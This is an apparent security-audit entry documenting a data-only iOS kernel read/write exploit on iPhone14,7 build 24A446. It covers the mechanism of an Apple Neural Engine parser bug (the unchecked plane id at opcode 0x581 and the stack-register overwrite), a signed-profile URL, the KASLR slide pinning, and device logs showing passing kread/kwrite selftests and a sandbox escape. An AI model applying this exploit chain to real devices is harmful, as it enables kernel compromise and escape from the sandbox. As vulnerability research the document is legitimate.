# Terminus / ANE F2 — kernel read/write on 24A446

**Status:** reached — data-only 64-bit kernel read/write measured on the device.
**Component:** `AppleH11ANEInterface` (ANE model parser / `populateAllIOBinds` / `populateBindIO`) via Terminus, exposed through lara-f2.
**Build:** iPhone14,7 (A15 / t8110), iOS 27.0.1 (24A446), kernel UUID `DC15DBFE-CEAA-3968-BF5F-C5B5C3587577`.

## Claim

On the audited build a sideloaded application can obtain arbitrary 64-bit kernel read/write and read/write a chosen kernel address with a verified read-back. The device log from lara-f2 v1.1.3 shows a complete Terminus initialisation, a passing `libkrw` selftest, VFS setup, and a sandbox escape.

This is the one branch in this audit that did **not** end in a negative result. The earlier closures (docs 01–12) still hold for the individual defects named there; kernel R/W here comes from a separate public ANE parser bug, not from those branches.

## Mechanism (from Terminus)

Sources: `Revealer-team/Terminus` (released 2026-12-25), `docs/EXPLOITATION.md` at https://github.com/Revealer-team/Terminus, and `Ping-2o/lara-f2`.

1. A crafted `.hwx` model is passed to `_ANEClient loadModel:options:qos:error:` with `kANEFModelType = kANEFModelPreCompiled` and `kANEFPerformanceStatsMask = @1`. `aned`'s patcher writes a DataVault copy which `aneVnodeTrustVerification` accepts.
2. A `__RUNTIME` planar-map operation with opcode **`0x581`** carries a 32-bit **plane id**. `HandleOperationCommand` stores it unchecked into `RtOperationDescription+0x84`; valid plane ids are only 0–3.
3. `populateAllIOBinds` and `populateBindIO` use the plane id as an unchecked index into 0x80-byte IOBind entries and stack arrays (B-store at `S+0xfc+4P`, A-add at `S+0xec+4P`). With `P` chosen to hit saved `x20` / `x21` / `x28`, the stack frame is rewritten.
4. `ANE_DoProgramCreate` then executes `str x21,[x20]` and `str x21,[x28,#0x1f20]` after a successful create. Attacker-chosen `x20` / `x21` therefore give an arbitrary 64-bit kernel write to a mapped writable address.
5. A sibling `sel0` path returns `*(u64*)(value+0x70)` through `out+0x80`, giving the read primitive when F2-B rewrites the ANE resource pointer. lara-f2 then exposes `kread*`/`kwrite*` through its `libkrw` backend.

Apple fixed the parser in iOS 27.3 beta 1 (`24C5037i`): `HandleOperationCommand` adds `lsr x8, x23, #0x22; cbnz reject` (plane id >= 4) and logs `%s: plane id %u out of range`. The 27.0 → 27.2 normalized diff is zero, so 27.0.1 is in the vulnerable range.

## Profile and KASLR slide

lara-f2 is profile-driven. The signed profile for this device is served at:

```
https://lara-f2-profiles.pages.dev/v1/profile/iPhone14,7/24A446.json
```

Properties measured on 2026-12-29:

* envelope `sha256 = 677fa5aac29fd92fc556843ac9097cb549014d381e96353e6ca43604bcf2b50a`
* Ed25519 verified with public-key fingerprint `343b81c8997b11a1` (`gLaraProfilePubKey` from `lara/kexploit/offsets_pubkey.h`)
* `completeness = 68/68`, `va_layout.bits = 39`, `generated_at = 2026-12-28T06:18:48Z`
* template hashes in the profile match our local Terminus resources: `read_s5_template.hwx` `ef3ebb89…b27c5`, `write_max_template.hwx` `e42142a4…8e280`, `write_exact6_template.hwx` `8c176a43…b636`, `zero_s5_template.hwx` `6b0c943a…0c8fc`

The KASLR slide is pinned by the decmpfs/LZFSE-derived page leak described in [cves/132412.md](../cves/132412.md), using the profile's `slide_leak` trigger (`lzfse_bvxn`, available on 27.0–27.2.1).

## Evidence

Source log on the device (pulled over USB/Network with `pymobiledevice3`): `<local>/lara.log`, 128 598 bytes, SHA-256 `8b9458bfadf83919a2de7cb729e1e2bdc1518f1a6bfdad1364958aee8a859f4d`. The publishable excerpt is [`evidence/13-terminus-krw.log`](../evidence/13-terminus-krw.log), produced by `tools/sanitize_evidence.py` (146 kept lines; 934 non-matching lines and 0 hex/blob lines dropped). The raw log is not published.

Key lines (verbatim from the sanitized excerpt):

```
lara started: 2026-12-29 15:34:13
(offs) PROFILE SELECTED source=cached-signed machine=iPhone14,7 build=24A446 va_bits=39 slide_pin=4
(offs) initialized from signed profile (va_bits=39)
[libkrw] slide pinned 0x30840000 loops=182 hits=1175 mask=0xf second=0
[libkrw] cal static=0xfffffff03784c000 fileset=0xfffffff037844000 candidate=1/1 slide=0x30840000
[libkrw] cal out80=0x100000cfef18ecf C=0x39400
[libkrw] init ok slide=0x30840000 C=0x39400 proc=0xffffffde1be97960 task=0xffffffde1be980c8 proc_ro=0xffffffdce8012668 ucred=0xffffffdd35fb8070 pmap=0xffffffde1be28680
[libkrw] PROC_ANCHOR pid_hash proc=0xffffffde1be97960 pid=3396 duration_ms=70.3
[libkrw] CONTEXT_VERIFY PASS proc=0xffffffde1be97960 task=0xffffffde1be980c8 proc_ro=0xffffffdce8012668
[libkrw] SOCKET_CARRIER ACTIVE page_pa=0x804c98000 alias=0xfffffff19baa0000 socket=0xffffffde1b200b80 scratch=0xfffffff03b743610
(ds) exploit success!
(ds) kernel_base:  0xfffffff037844000
(ds) kernel_slide: 0x30840000
[selftest] kread64(staticBase=0xfffffff03784c000) r=0 val=0x100000cfeedfacf expect=0x100000cfeedfacf PASS
[selftest] kread64(filesetBase=0xfffffff037844000) r=0 val=0x100000cfeedfacf expect=0x100000cfeedfacf PASS
[selftest] kwrite64(scratch=0xfffffff03b743610,0x4141414141414141) r=0 verify=0x4141414141414141 PASS dt=0.0ms
[selftest] kwrite64 restore r=0 verify=0x0 expect=0x0 PASS dt=0.0ms
[selftest] done
(ds) libkrw selftest rc=0
vfs ready!
sandbox escape ready!
(rc.term) Finished successfully (synthetic=1 thread=0xffffffde1c80a950)
remote call initialized on SpringBoard
```

Aggregate from the excerpt:

* Terminus runtime initialised: `loads=4 retargets=4`, templates `read_template/write_max_template/write_exact6_template/zero_h18_template`, subtype 5, `geom=redirect`, `zero_maps=2`.
* KASLR slide pinned: `0x30840000`; `kbase = 0xfffffff037844000`.
* Context verified: kernel `task` / `proc_ro` / `ucred` / `pmap` all non-zero; `pid_hash` found the running process in `70.3 ms`.
* `libkrw` selftest: `kread64`, `kwrite64`, `kwrite32/16/8`, restore — all `PASS`, `selftest rc=0`.
* `vfs ready!` and `sandbox escape ready!` were reached; `remote call initialized on SpringBoard` followed.
* `xpf start error: Failed to open kernelcache` is logged at startup because no kernelcache was imported into the app; it did **not** stop the Terminus runtime.

## Gate

`python tools/gate.py G-TERMINUS-KRW` checks all nine literals above in `evidence/13-terminus-krw.log`, extracts the pinned slide and kernel base, and fails if a `panic` line appears:

```
G-TERMINUS-KRW   PASS Terminus / ANE F2 reaches kernel R/W on 24A446 and its selftest passes
                      markers=9/9 slide=0x30840000 kbase=0xfffffff037844000 panic_lines=0
```

## Build caveat (local reproduction)

Our local arm64e `xcross` build of lara-f2 crashed in dyld before `main`:

* `EXC_BAD_ACCESS / SIGBUS / EXC_ARM_PAC_FAIL at 0x00000000dac11a30` in `readClass(objc_class*, bool, bool)` / `load_categories_nolock`;
* `slice_uuid 4c4c4415-5555-3144-a180-239a84e538ab` matched our xcross-built binary;
* switching the xcross build to **arm64** (non-PAC ABI) produced a launchable IPA; the log above is from that arm64 build;
* the official Xcode/macOS arm64e build from Ping-2o is the reference arm64e path.

## How to falsify

Run the same profile on iOS 27.3 beta 1 (`24C5037i`): the added plane-id range check must reject the model with `plane id %u out of range`. Alternatively produce a 24A446 run where `CONTEXT_VERIFY PASS`, `SOCKET_CARRIER ACTIVE` or `(ds) libkrw selftest rc=0` is absent; gate `G-TERMINUS-KRW` then returns `FAIL`.

## What this does and does not prove

* Proves: data-only 64-bit kernel read/write on the audited device and build; the signed profile and templates are accepted; KASLR slide is pinned.
* Does not prove: an SPTM bypass, kernel code execution, persistence, or a full jailbreak.
